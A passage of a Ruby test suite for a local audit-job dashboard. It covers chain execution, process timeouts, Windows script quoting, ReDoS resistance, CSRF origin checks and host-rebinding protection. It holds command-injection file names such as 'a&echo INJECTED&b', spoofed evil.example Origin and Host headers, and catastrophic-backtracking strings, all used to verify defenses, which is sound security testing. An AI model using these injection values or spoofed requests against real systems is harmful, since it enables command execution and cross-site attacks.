
    assert job_store.delete("step-del")

    manifest = AuditManager::ChainRunner.new(config: @config).run_chain("resilient-chain")
    assert_equal "error", manifest["status"]
    assert_equal 2, manifest["steps"].size
    assert_equal "error", manifest["steps"][0]["status"]
    assert_includes manifest["steps"][0]["handoff_error"], "not found"
    assert_equal "ok", manifest["steps"][1]["status"]
    assert File.file?(File.join(manifest["run_dir"], "manifest.json"))
    assert_equal manifest["chain_run_id"], chain_store.latest_run("resilient-chain")["chain_run_id"]
  end

  def test_ui_flags_chain_steps_whose_jobs_were_deleted
    job_store = AuditManager::JobStore.new(@config)
    %w[ui-step-a ui-step-b].each do |id|
      job_store.save({ "id" => id, "name" => id, "enabled" => true, "repo_dir" => @repo_dir,
                       "source_type" => "inline", "timeout_sec" => 15 },
                     inline_script: "#!/usr/bin/env bash\necho ok\n", creating: true)
    end
    AuditManager::ChainStore.new(@config).save({ "id" => "ui-broken", "name" => "UI Broken", "enabled" => true,
                                                 "steps" => %w[ui-step-a ui-step-b], "handoff_mode" => "best_effort",
                                                 "stop_on_error" => true }, creating: true)

    get "/"
    assert_includes last_response.body, "It is used by these chains, which will stop running until edited: UI Broken."
    assert job_store.delete("ui-step-a")

    get "/chains"
    assert_predicate last_response, :ok?
    assert_includes last_response.body, "chain-step-pill is-missing"
    assert_equal 2, last_response.body.scan('disabled title="Cannot run: one or more steps reference deleted jobs. Edit the chain to fix the steps."').length

    post "/chains/ui-broken/run"
    assert_predicate last_response, :redirect?
    assert_includes URI.decode_www_form_component(last_response.location), "no longer exist: ui-step-a"
  end

  def test_dashboard_disables_bulk_run_without_enabled_jobs
    job_store = AuditManager::JobStore.new(@config)

    get "/"
    assert_match(/<button type="submit" class="btn btn-ghost" disabled title=/, last_response.body)
    assert_match(/<button type="submit" class="btn btn-secondary" disabled title=/, last_response.body)

    job_store.save({ "id" => "disabled-job", "name" => "Disabled Job", "enabled" => false, "repo_dir" => @repo_dir,
                     "source_type" => "inline", "timeout_sec" => 15 },
                   inline_script: "#!/usr/bin/env bash\necho ok\n", creating: true)
    get "/"
    assert_match(/<button type="submit" class="btn btn-ghost" disabled title=/, last_response.body)
    assert_match(/<button type="submit" class="btn btn-secondary" disabled title=/, last_response.body)

    job_store.save({ "id" => "enabled-job", "name" => "Enabled Job", "enabled" => true, "repo_dir" => @repo_dir,
                     "source_type" => "inline", "timeout_sec" => 15 },
                   inline_script: "#!/usr/bin/env bash\necho ok\n", creating: true)
    get "/"
    refute_match(/disabled title="No enabled jobs to run\./, last_response.body)
    assert_match(/<button type="submit" class="btn btn-secondary">/, last_response.body)
  end

  def test_chain_step_outcomes_honor_stop_on_error
    runner = AuditManager::ChainRunner.new(config: @config)

    # outcome => [overall_status, stop_reason used only when the chain stops]
    expectations = {
      "error" => ["error", "step_failed"],
      "timeout" => ["timeout", "step_failed"],
      "invalid_output" => ["error", "invalid_handoff"],
      "ok" => ["ok", nil]
    }

    expectations.each do |outcome, (expected_overall, expected_stop_reason)|
      [false, true].each do |stop_on_error|
        state = {
          step_records: [],
          prev_step: nil,
          latest_worktree_by_repo: {},
          overall_status: "ok",
          stop_reason: nil,
          stopped: false
        }
        chain = { "stop_on_error" => stop_on_error }
        step_entry = { "status" => outcome, "step_index" => 1 }
        extracted = { valid: true, data: { "continue" => true } }

        runner.send(
          :apply_step_outcome!,
          state,
          chain: chain,
          step_entry: step_entry,
          extracted: extracted,
          total_steps: 2
        )

        label = "#{outcome}/stop_on_error=#{stop_on_error}"
        should_stop = stop_on_error && outcome != "ok"
        assert_equal expected_overall, state[:overall_status], "#{label}: overall_status"
        assert_equal should_stop, state[:stopped], "#{label}: stopped"
        if should_stop
          assert_equal expected_stop_reason, state[:stop_reason], "#{label}: stop_reason"
        else
          assert_nil state[:stop_reason], "#{label}: stop_reason"
        end
      end
    end
  end

  def test_chain_continues_after_invalid_output_when_stop_on_error_false
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)

    plain_script = "#!/usr/bin/env bash\necho '# plain markdown, no handoff'\n"
    ok_script = <<~SH
      #!/usr/bin/env bash
      echo "# Continued OK"
      echo '```json klim-handoff'
      echo '{"continue": true, "severity": "info", "summary": "continued", "next_focus": [], "data": {}}'
      echo '```'
    SH

    job_store.save(
      { "id" => "bad-handoff", "name" => "Bad Handoff", "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 15 },
      inline_script: plain_script,
      creating: true
    )
    job_store.save(
      { "id" => "after-bad", "name" => "After Bad", "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 15 },
      inline_script: ok_script,
      creating: true
    )
    chain_store.save(
      {
        "id" => "lenient-strict-chain",
        "name" => "Lenient Strict Chain",
        "enabled" => true,
        "steps" => %w[bad-handoff after-bad],
        "handoff_mode" => "strict",
        "stop_on_error" => false
      },
      creating: true
    )

    manifest = AuditManager::ChainRunner.new(config: @config).run_chain("lenient-strict-chain")
    assert_equal "invalid_output", manifest["steps"][0]["status"]
    assert_equal "ok", manifest["steps"][1]["status"]
    assert_equal "error", manifest["status"]
    assert_nil manifest["stop_reason"]
  end

  def test_chain_runner_preserves_worktree_branch_across_intermediate_read_only_step
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)

    step1_script, step2_script, step3_script = if AuditManager::Platform.windows?
                                                 [
                                                   "Set-Content -Path step1.txt -Value 'from-step-1'\nWrite-Output '# Step 1 Wrote File'\n",
                                                   "Write-Output '# Step 2 Read-Only Review'\nWrite-Output \"prev_branch=$($env:KLIM_PREV_WORKTREE_BRANCH)\"\n",
                                                   "if (-not (Test-Path step1.txt)) { exit 1 }\nSet-Content -Path step3.txt -Value 'from-step-3'\nWrite-Output '# Step 3 Continued Branch'\n"
                                                 ]
                                               else
                                                 [
                                                   <<~SH,
                                                     #!/usr/bin/env bash
                                                     set -euo pipefail
                                                     echo "from-step-1" > step1.txt
                                                     echo "# Step 1 Wrote File"
                                                   SH
                                                   <<~SH,
                                                     #!/usr/bin/env bash
                                                     set -euo pipefail
                                                     echo "# Step 2 Read-Only Review"
                                                     echo "prev_branch=${KLIM_PREV_WORKTREE_BRANCH:-}"
                                                   SH
                                                   <<~SH
                                                     #!/usr/bin/env bash
                                                     set -euo pipefail
                                                     test -f step1.txt
                                                     echo "from-step-3" > step3.txt
                                                     echo "# Step 3 Continued Branch"
                                                   SH
                                                 ]
                                               end

    job_store.save({
                     "id" => "wt-step-1",
                     "name" => "WT Step 1",
                     "enabled" => true,
                     "repo_dir" => @repo_dir,
                     "workspace_mode" => "worktree_write",
                     "source_type" => "inline",
                     "timeout_sec" => 30
                   }, inline_script: step1_script, creating: true)

    job_store.save({
                     "id" => "ro-step-2",
                     "name" => "RO Step 2",
                     "enabled" => true,
                     "repo_dir" => @repo_dir,
                     "workspace_mode" => "read_only",
                     "source_type" => "inline",
                     "timeout_sec" => 30
                   }, inline_script: step2_script, creating: true)

    job_store.save({
                     "id" => "wt-step-3",
                     "name" => "WT Step 3",
                     "enabled" => true,
                     "repo_dir" => @repo_dir,
                     "workspace_mode" => "worktree_write",
                     "source_type" => "inline",
                     "timeout_sec" => 30
                   }, inline_script: step3_script, creating: true)

    chain_store.save({
                       "id" => "wt-ro-wt-chain",
                       "name" => "WT -> RO -> WT",
                       "enabled" => true,
                       "steps" => ["wt-step-1", "ro-step-2", "wt-step-3"],
                       "handoff_mode" => "best_effort",
                       "stop_on_error" => true
                     }, creating: true)

    manifest = AuditManager::ChainRunner.new(config: @config).run_chain("wt-ro-wt-chain")
    assert_equal "ok", manifest["status"]
    branch1 = manifest["steps"][0]["worktree_branch"]
    branch3 = manifest["steps"][2]["worktree_branch"]
    assert branch1 && !branch1.empty?
    assert_nil manifest["steps"][1]["worktree_branch"]
    assert branch3 && !branch3.empty?
    assert_includes File.read(manifest["steps"][1]["report_file"]), "prev_branch=#{branch1}"

    # Main working tree stays untouched
    refute_path_exists File.join(@repo_dir, "step1.txt")
    refute_path_exists File.join(@repo_dir, "step3.txt")

    # Final worktree branch contains both step1.txt and step3.txt
    files_out, _err, st = Open3.capture3("git", "ls-tree", "-r", "--name-only", branch3, chdir: @repo_dir)
    assert_predicate st, :success?
    assert_includes files_out.lines.map(&:strip), "step1.txt"
    assert_includes files_out.lines.map(&:strip), "step3.txt"
  end

  def test_process_runner_handles_ok_error_and_timeout
    ok = AuditManager::ProcessRunner.run(
      [RbConfig.ruby, "-e", 'puts ENV["KLIM_TEST_VAL"]'],
      env: { "KLIM_TEST_VAL" => "hello-seam" },
      chdir: @repo_dir,
      timeout_sec: 5
    )
    assert_equal "ok", ok[:status]
    assert_equal 0, ok[:exit_code]
    refute ok[:timed_out]
    assert_equal "hello-seam", ok[:stdout].strip

    fail_res = AuditManager::ProcessRunner.run(
      [RbConfig.ruby, "-e", 'warn "boom"; exit 3'],
      chdir: @repo_dir,
      timeout_sec: 5
    )
    assert_equal "error", fail_res[:status]
    assert_equal 3, fail_res[:exit_code]
    assert_includes fail_res[:stderr], "boom"

    timed = AuditManager::ProcessRunner.run(
      [RbConfig.ruby, "-e", "sleep 10"],
      chdir: @repo_dir,
      timeout_sec: 0.3
    )
    assert_equal "timeout", timed[:status]
    assert timed[:timed_out]
    assert_nil timed[:exit_code]
  end

  def test_platform_gated_scripts_powershell_and_windows_rubyw
    assert_equal ".ps1", @config.default_script_ext(windows: true)
    assert_equal ".sh", @config.default_script_ext(windows: false)
    assert @config.default_runner_script_path(windows: true).end_with?("default_agent_runner.ps1")
    assert File.file?(@config.default_runner_script_path(windows: true))
    assert_includes @config.default_inline_script(windows: true), "$ErrorActionPreference"
    assert_includes @config.default_inline_script(windows: false), "#!/usr/bin/env bash"

    script_store = AuditManager::ScriptStore.new(@config)
    win_tpl = script_store.templates(windows: true)
    posix_tpl = script_store.templates(windows: false)
    assert_includes win_tpl["agy_readonly"], "$ErrorActionPreference"
    assert_includes win_tpl["quick_git_summary"], "Write-Output"
    assert_includes posix_tpl["quick_git_summary"], "#!/usr/bin/env bash"

    runner = AuditManager::Runner.new(config: @config)
    win_ps_cmd = runner.send(:resolve_script_command, "C:/klim/scripts/audit.ps1", windows: true)
    assert_includes win_ps_cmd, "-NoProfile"
    assert_includes win_ps_cmd, "-NonInteractive"
    assert_includes win_ps_cmd, "-ExecutionPolicy"
    assert_includes win_ps_cmd, "Bypass"
    assert_includes win_ps_cmd, "-WindowStyle"
    assert_includes win_ps_cmd, "Hidden"
    assert_equal ["-File", "C:/klim/scripts/audit.ps1"], win_ps_cmd.last(2)

    assert_equal ["cmd.exe", "/d", "/s", "/c", " C:/klim/scripts/run.cmd"],
                 runner.send(:resolve_script_command, "C:/klim/scripts/run.cmd", windows: true)
    AuditManager::AgentRegistry.stub(:resolve_binary, "/opt/pwsh") do
      assert_equal ["/opt/pwsh", "-NoProfile", "-NonInteractive", "-File", "/tmp/audit.ps1"], runner.send(:resolve_script_command, "/tmp/audit.ps1", windows: false)
    end

    scheduler = AuditManager::Scheduler.new(@config)
    Dir.mktmpdir do |fake_bin|
      ruby_exe = File.join(fake_bin, "ruby.exe")
      rubyw_exe = File.join(fake_bin, "rubyw.exe")
      File.write(ruby_exe, "")
      assert_equal ruby_exe, scheduler.send(:resolve_windows_ruby_bin, ruby_exe)

      File.write(rubyw_exe, "")
      assert_equal rubyw_exe, scheduler.send(:resolve_windows_ruby_bin, ruby_exe)
    end
  end

  def test_windows_cmd_script_invocation_escapes_metacharacters
    runner = AuditManager::Runner.new(config: @config)
    cmd = runner.send(:resolve_script_command, "C:/dir with spaces/a&b^%TEMP%!run.cmd", windows: true)
    assert_equal ["cmd.exe", "/d", "/s", "/c", " C:/dir^ with^ spaces/a^&b^^^%TEMP^%^!run.cmd"], cmd

    bat = runner.send(:resolve_script_command, "C:/tmp/a&echo INJECTED&b/run.bat", windows: true)
    assert_equal ["cmd.exe", "/d", "/s", "/c", " C:/tmp/a^&echo^ INJECTED^&b/run.bat"], bat
  end

  def test_windows_cmd_script_executes_paths_with_metacharacters
    skip "cmd.exe execution checks require Windows" unless AuditManager::Platform.windows?

    runner = AuditManager::Runner.new(config: @config)
    ["with spaces & ^ %TEMP% !bang!", "a&echo INJECTED&b"].each do |name|
      dir = File.join(@tmp_dir, name)
      FileUtils.mkdir_p(dir)
      script = File.join(dir, "run.cmd")
      File.binwrite(script, "@echo OFF\r\necho CMD_SCRIPT_OK\r\n")
      out, err, st = AuditManager::ProcessRunner.capture(
        *runner.send(:resolve_script_command, script, windows: true), chdir: @tmp_dir
      )
      assert_predicate st, :success?, err
      assert_includes out, "CMD_SCRIPT_OK"
      refute_includes out, "INJECTED"
    end
  end

  def test_linear_time_fenced_json_and_slugify_resist_redos
    drafter = AuditManager::AgentDrafter.new

    # Normal extraction with inline prose fence mention, multiple fences, and tag preference
    md = <<~MD
      Use ```json for output and ```json klim-handoff at the end.
      ```bash
      echo "hi"
      ```
      ```json
      {"kind": "generic"}
      ```
      ```json klim-chain-draft
      {"kind": "tagged"}
      ```
      ```json klim-handoff
      {"continue": true, "severity": "low", "summary": "done"}
      ```
    MD
    assert_equal({ "kind" => "tagged" }, drafter.extract_json(md, fence_tag: "klim-chain-draft"))
    handoff = AuditManager::ChainHandoff.extract(md)
    assert handoff[:found]
    assert handoff[:valid]
    assert_equal "done", handoff[:data]["summary"]

    # Adversarial repeated fence/hyphen payloads must complete in linear time
    t0 = Process.clock_gettime(Process::CLOCK_MONOTONIC)
    res1 = AuditManager::ChainHandoff.extract("```json\tklim-handoff" * 10_000)
    res2 = drafter.extract_json("```json\n" * 10_000)
    slug = drafter.slugify("-" * 50_000)
    prefixed = drafter.prefixed_slug("draft", "---___hello world---___", max_len: 12)
    empty_prefixed = drafter.prefixed_slug("draft", "------")
    elapsed = Process.clock_gettime(Process::CLOCK_MONOTONIC) - t0

    refute res1[:found]
    assert_nil res2
    assert_equal "", slug
    assert_equal "draft-hello-world", prefixed
    assert_equal "draft", empty_prefixed
    assert_operator elapsed, :<, 1.0
  end

  def test_error_hierarchy_and_module_utilities
    assert_operator AuditManager::ValidationError, :<, AuditManager::Error
    assert_operator AuditManager::Error, :<, StandardError

    assert_instance_of Module, AuditManager::GitInspector
    assert_instance_of Module, AuditManager::MarkdownRenderer
    refute_respond_to AuditManager::MarkdownRenderer, :sanitize_tree!
  end

  def test_cli_cron_status_does_not_raise
    stub_scheduler = Object.new
    stub_scheduler.define_singleton_method(:status) { { ok: true, content: "# managed by klim\n" } }
    AuditManager::Scheduler.stub(:new, stub_scheduler) do
      code, out, err = run_cli(["cron", "status"])
      assert_equal 0, code, err
      assert_includes out, "# managed by klim"
    end

    stub_scheduler.define_singleton_method(:status) { { ok: false, error: "crontab is unavailable" } }
    AuditManager::Scheduler.stub(:new, stub_scheduler) do
      code, out, err = run_cli(["cron", "status"])
      assert_equal 1, code
      assert_empty out
      assert_includes err, "crontab is unavailable"
    end
  end

  def test_git_inspector_smoke_on_temp_repo
    info = AuditManager::GitInspector.inspect_detailed(@repo_dir)
    assert_equal true, info["exists"]
    assert_equal true, info["is_git_repo"]
    assert_equal File.expand_path(@repo_dir), info["path"]
    refute_empty info["branch"].to_s
    assert_equal "Initial commit", info["commit"]["message"]

    assert_includes AuditManager::GitInspector.discover_local_repos(roots: [@tmp_dir]), File.expand_path(@repo_dir)
  end

  def test_job_store_script_validation_precedes_workspace_mode
    store = AuditManager::JobStore.new(@config)
    err = assert_raises(AuditManager::ValidationError) do
      store.save(
        {
          "id" => "multi-fault",
          "name" => "Multi Fault",
          "repo_dir" => @repo_dir,
          "source_type" => "inline",
          "workspace_mode" => "bogus",
          "timeout_sec" => "60"
        },
        inline_script: "",
        creating: true
      )
    end
    assert_includes err.message, "script content is empty"
  end

  def test_ui_security_headers_csrf_protection_and_not_found
    get "/"
    assert_equal 200, last_response.status
    assert_equal "DENY", last_response.headers["X-Frame-Options"]
    assert_equal "nosniff", last_response.headers["X-Content-Type-Options"]
    assert_equal "same-origin", last_response.headers["Referrer-Policy"]
    assert_includes last_response.headers["Content-Security-Policy"].to_s, "frame-ancestors 'none'"
    refute_includes last_response.headers["Content-Security-Policy"].to_s, "'unsafe-inline'"

    # Cross-origin POST via Origin, null Origin, Referer, or Sec-Fetch-Site (cross-site/same-site) must be blocked
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" }, { "HTTP_ORIGIN" => "https://evil.example" }
    assert_equal 403, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]

    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" }, { "HTTP_ORIGIN" => "null" }
    assert_equal 403, last_response.status

    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_ORIGIN" => nil, "HTTP_REFERER" => "https://evil.example/form" }
    assert_equal 403, last_response.status

    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" }, { "HTTP_SEC_FETCH_SITE" => "cross-site" }
    assert_equal 403, last_response.status

    # Same-site (different origin, same site) fetch metadata must also be blocked
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" }, { "HTTP_SEC_FETCH_SITE" => "same-site" }
    assert_equal 403, last_response.status

    # Same-origin fetch metadata without Origin/Referer must still succeed
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" }, { "HTTP_SEC_FETCH_SITE" => "same-origin" }
    assert_equal 200, last_response.status

    # No Origin/Referer/Sec-Fetch-Site at all must fail closed
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_ORIGIN" => nil, "HTTP_REFERER" => nil, "HTTP_SEC_FETCH_SITE" => nil }
    assert_equal 403, last_response.status
    assert_equal "application/json", last_response.content_type

    # Different port on loopback must also be blocked
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_HOST" => "127.0.0.1:4567", "SERVER_NAME" => "127.0.0.1", "SERVER_PORT" => "4567",
           "HTTP_ORIGIN" => "http://127.0.0.1:9999" }
    assert_equal 403, last_response.status

    # Origin with userinfo must be blocked even when host/port match
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_HOST" => "127.0.0.1:4567", "SERVER_NAME" => "127.0.0.1", "SERVER_PORT" => "4567",
           "HTTP_ORIGIN" => "http://evil.example@127.0.0.1:4567" }
    assert_equal 403, last_response.status

    # Origin with mismatched scheme (https vs http) must be blocked even when host/port match
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_HOST" => "127.0.0.1:4567", "SERVER_NAME" => "127.0.0.1", "SERVER_PORT" => "4567",
           "HTTP_ORIGIN" => "https://127.0.0.1:4567" }
    assert_equal 403, last_response.status

    # Same-origin loopback (localhost <-> 127.0.0.1 on same port) must succeed
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_HOST" => "127.0.0.1:4567", "SERVER_NAME" => "127.0.0.1", "SERVER_PORT" => "4567",
           "HTTP_ORIGIN" => "http://localhost:4567" }
    assert_equal 200, last_response.status

    # Clean 404 for HTML and JSON API
    get "/nonexistent-page"
    assert_equal 404, last_response.status
    assert_includes last_response.body, "Back to Dashboard"

    get "/api/nonexistent-endpoint"
    assert_equal 404, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]
  end

  def test_ui_json_responses_keep_content_type_and_status
    get "/health"
    assert_equal 200, last_response.status
    assert_equal "application/json", last_response.content_type
    assert_equal({ "status" => "ok", "jobs_count" => 0 }, JSON.parse(last_response.body))

    get "/api/status"
    assert_equal 200, last_response.status
    assert_equal "application/json", last_response.content_type

    get "/api/prompts"
    assert_equal 200, last_response.status
    assert_equal "application/json", last_response.content_type

    post "/api/jobs", JSON.generate([]), "CONTENT_TYPE" => "application/json"
    assert_equal 400, last_response.status
    assert_equal "application/json", last_response.content_type
    assert_equal "Request body must be a JSON object.", JSON.parse(last_response.body)["error"]

    post "/api/jobs", JSON.generate({}), "CONTENT_TYPE" => "application/json"
    assert_equal 422, last_response.status
    assert_equal "application/json", last_response.content_type
    assert_equal "No job definitions provided.", JSON.parse(last_response.body)["error"]

    job = {
      "id" => "json-helper-job",
      "name" => "JSON Helper Job",
      "repo_dir" => @repo_dir,
      "source_type" => "prompt",
      "audit_prompt" => "Inspect the repository.",
      "timeout_sec" => 60
    }
    post "/api/jobs", JSON.generate({ "jobs" => [job] }), "CONTENT_TYPE" => "application/json"
    assert_equal 201, last_response.status
    assert_equal "application/json", last_response.content_type
    assert_equal true, JSON.parse(last_response.body)["ok"]

    get "/api/missing"
    assert_equal 404, last_response.status
    assert_equal "application/json", last_response.content_type
    assert_equal "Not found.", JSON.parse(last_response.body)["error"]
  end

  def test_unsafe_request_without_origin_headers_is_rejected
    no_headers = { "HTTP_ORIGIN" => nil, "HTTP_REFERER" => nil, "HTTP_SEC_FETCH_SITE" => nil }

    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" }, no_headers
    assert_equal 403, last_response.status

    # A valid same-origin Referer is still accepted as a fallback.
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         { "HTTP_ORIGIN" => nil, "HTTP_SEC_FETCH_SITE" => nil, "HTTP_REFERER" => "http://127.0.0.1/form" }
    assert_equal 200, last_response.status
  end

  def test_unsafe_request_with_unknown_fetch_site_is_rejected
    %w[none bogus].each do |site|
      post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
           { "HTTP_SEC_FETCH_SITE" => site }
      assert_equal 403, last_response.status
    end
  end

  def test_ui_static_assets_carry_security_headers
    # Static files are served before `before` filters run, so they rely on
    # static_headers instead; the coverage claim must include them.
    ["/app.js", "/style.css"].each do |asset|
      get asset
      assert_equal 200, last_response.status, "expected #{asset} to be served"
      assert_equal "DENY", last_response.headers["X-Frame-Options"]
      assert_equal "nosniff", last_response.headers["X-Content-Type-Options"]
      assert_equal "same-origin", last_response.headers["Referrer-Policy"]
      assert_includes last_response.headers["Content-Security-Policy"].to_s, "frame-ancestors 'none'"
      refute_includes last_response.headers["Content-Security-Policy"].to_s, "'unsafe-inline'"
    end
  end

  def test_ui_pages_have_no_inline_scripts_handlers_or_styles
    # Seed one of each record so the edit and list pages render with real rows.
    AuditManager::JobStore.new(@config).save(
      {
        "id" => "inline-check-job",
        "name" => "Inline Check Job",
        "enabled" => false,
        "repo_dir" => @repo_dir,
        "source_type" => "inline",
        "timeout_sec" => "30"
      },
      inline_script: "#!/usr/bin/env bash\necho '# Inline Check'\n",
      creating: true
    )
    AuditManager::PromptStore.new(@config).save(
      {
        "id" => "inline-check-prompt",
        "title" => "Inline Check Prompt",
        "description" => "Seeded for the inline-content sweep.",
        "content" => "Check the repository.\n"
      },
      creating: true
    )
    AuditManager::ScriptStore.new(@config).save(
      "inline-check-script",
      "#!/usr/bin/env bash\necho '# Inline Check Script'\n",
      creating: true
    )
    AuditManager::ChainStore.new(@config).save(
      {
        "id" => "inline-check-chain",
        "name" => "Inline Check Chain",
        "steps" => %w[inline-check-job],
        "cron_expr" => "0 3 * * *",
        "handoff_mode" => "strict",
        "stop_on_error" => true,
        "enabled" => false
      },
      creating: true
    )

    pages = {
      "/" => 200,
      "/jobs/new" => 200,
      "/jobs/inline-check-job/edit" => 200,
      "/prompts" => 200,
      "/prompts/new" => 200,
      "/prompts/inline-check-prompt/edit" => 200,
      "/scripts" => 200,
      "/scripts/new" => 200,
      "/scripts/inline-check-script/edit" => 200,
      "/chains" => 200,
      "/chains/new" => 200,
      "/chains/inline-check-chain/edit" => 200,
      "/reports" => 200,
      "/system" => 200,
      "/logs" => 200,
      "/cron" => 200,
      "/nonexistent-page" => 404
    }

    pages.each do |path, expected_status|
      get path
      assert_equal expected_status, last_response.status, "expected #{path} to render"
      # Bare <script> only: the layout's external defer script has src=.
      refute_match(/<script(?![^>]*\bsrc\s*=)/i, last_response.body, "expected no inline script on #{path}")
      refute_match(/<style\b/i, last_response.body, "expected no <style> on #{path}")
      refute_match(/\son\w+\s*=/i, last_response.body, "expected no on* handler attribute on #{path}")
      refute_match(/\sstyle\s*=/i, last_response.body, "expected no style attribute on #{path}")
    end

    # Confirm dialogs ride on data-confirm for the delegated app.js handler
    get "/cron"
    assert_includes last_response.body, "data-confirm="

    # Job form server data moved to data attributes parsed by app.js
    get "/jobs/new"
    assert_includes last_response.body, 'id="job-form"'
    assert_includes last_response.body, "data-agent-profiles="
    assert_includes last_response.body, "data-prompt-presets="
    assert_includes last_response.body, "data-i18n="
  end

  def test_ui_rejects_non_loopback_host_headers
    evil_host = { "HTTP_HOST" => "evil.example:4567", "SERVER_NAME" => "evil.example", "SERVER_PORT" => "4567" }

    # Safe method with a rebinding Host
    get "/", {}, evil_host
    assert_equal 403, last_response.status

    # Static assets are covered by the same middleware
    get "/app.js", {}, evil_host
    assert_equal 403, last_response.status

    # Rebinding POST: attacker controls both Host and Origin, so the
    # same-origin check alone would pass; the Host check must stop it.
    post "/api/script-check", { content: "#!/usr/bin/env bash\necho ok\n" },
         evil_host.merge("HTTP_ORIGIN" => "http://evil.example:4567", "HTTP_SEC_FETCH_SITE" => "same-origin")
    assert_equal 403, last_response.status

    # Loopback hosts (with and without ports, names and IPs) keep working
    get "/", {}, { "HTTP_HOST" => "localhost:4567", "SERVER_NAME" => "localhost", "SERVER_PORT" => "4567" }
    assert_equal 200, last_response.status

    get "/", {}, { "HTTP_HOST" => "[::1]:4567", "SERVER_NAME" => "[::1]", "SERVER_PORT" => "4567" }
    assert_equal 200, last_response.status

    get "/", {}, { "HTTP_HOST" => "127.0.0.2:4567", "SERVER_NAME" => "127.0.0.2", "SERVER_PORT" => "4567" }
    assert_equal 200, last_response.status
  end

  def test_ui_rejects_forwarded_and_empty_host_headers
    # A loopback Host must not launder a non-loopback forwarded host:
    # HostAuthorization checks X-Forwarded-Host as well as Host.
    get "/", {},
        { "HTTP_HOST" => "127.0.0.1:4567", "SERVER_NAME" => "127.0.0.1", "SERVER_PORT" => "4567",
          "HTTP_X_FORWARDED_HOST" => "evil.example" }
    assert_equal 403, last_response.status

    # Empty Host is not a loopback host either. Rack::Test cannot omit
    # HTTP_HOST (nil falls back to SERVER_NAME), so empty is the
    # expressible form here.
    get "/", {}, { "HTTP_HOST" => "" }
    assert_equal 403, last_response.status
  end

  def test_ui_rejects_trailing_dot_loopback_host_headers
    # Trailing-dot loopback spellings are rejected fail-closed (403),
    # consistent with rack-protection; see SECURITY.md.
    get "/", {}, { "HTTP_HOST" => "localhost.:4567", "SERVER_NAME" => "localhost.", "SERVER_PORT" => "4567" }
    assert_equal 403, last_response.status

    get "/", {}, { "HTTP_HOST" => "127.0.0.1.:4567", "SERVER_NAME" => "127.0.0.1.", "SERVER_PORT" => "4567" }
    assert_equal 403, last_response.status
  end

  def test_ui_job_form_hides_inactive_source_panels_by_default
    # New-job default (source_type "prompt") hides both panels server-side,
    # so there is no flash before app.js toggleSourceType() runs.
    get "/jobs/new"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'class="source-panel is-hidden" id="inline-script-group"'
    assert_includes last_response.body, 'class="source-panel is-hidden" id="file-script-group"'

    store = AuditManager::JobStore.new(@config)
    store.save(
      {
        "id" => "panel-inline-job",
        "name" => "Panel Inline",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "audit_prompt" => "Check repo",
        "source_type" => "inline",
        "timeout_sec" => "60",
        "cron_expr" => "*/30 * * * *"
      },
      inline_script: "#!/usr/bin/env bash\necho ok\n",
      creating: true
    )
    get "/jobs/panel-inline-job/edit"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'class="source-panel" id="inline-script-group"'
    assert_includes last_response.body, 'class="source-panel is-hidden" id="file-script-group"'

    store.save(
      {
        "id" => "panel-file-job",
        "name" => "Panel File",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "audit_prompt" => "Check repo",
        "source_type" => "file",
        "script_path" => File.join(@repo_dir, "audit.sh"),
        "timeout_sec" => "60",
        "cron_expr" => "*/30 * * * *"
      },
      creating: true
    )
    get "/jobs/panel-file-job/edit"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'class="source-panel is-hidden" id="inline-script-group"'
    assert_includes last_response.body, 'class="source-panel" id="file-script-group"'

    # Cloning carries the source job's source_type into the new-job form:
    # panel visibility follows the cloned job, not the prompt default.
    get "/jobs/new?clone_from=panel-inline-job"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'class="source-panel" id="inline-script-group"'
    assert_includes last_response.body, 'class="source-panel is-hidden" id="file-script-group"'

    get "/jobs/new?clone_from=panel-file-job"
    assert_equal 200, last_response.status
    assert_includes last_response.body, 'class="source-panel is-hidden" id="inline-script-group"'
    assert_includes last_response.body, 'class="source-panel" id="file-script-group"'
  end

  def test_ui_host_authorization_allows_all_hosts_for_non_loopback_bind
    assert AuditManager::DashboardApp.loopback_bind?("127.0.0.1")
    assert AuditManager::DashboardApp.loopback_bind?("127.0.0.2")
    assert AuditManager::DashboardApp.loopback_bind?("localhost")
    assert AuditManager::DashboardApp.loopback_bind?("[::1]")
    # Shorthand/numeric loopback spellings Puma accepts but IPAddr rejects;
    # stub getaddrinfo so Windows' resolver differences and real DNS lookups
    # cannot make this OS-dependent or stall the suite.
    shorthand_loopbacks = %w[127.1 2130706433 0x7f000001 0177.0.0.1]
    fake_addrinfo = Struct.new(:ip_address)
    resolver = lambda do |host, *_args|
      ip = shorthand_loopbacks.include?(host) ? "127.0.0.1" : "93.184.216.34"
      [fake_addrinfo.new(ip)]
    end
    Addrinfo.stub(:getaddrinfo, resolver) do
      shorthand_loopbacks.each do |bind|
        assert AuditManager::DashboardApp.loopback_bind?(bind), "expected #{bind} to count as loopback"
      end
      refute AuditManager::DashboardApp.loopback_bind?("0.0.0.0")
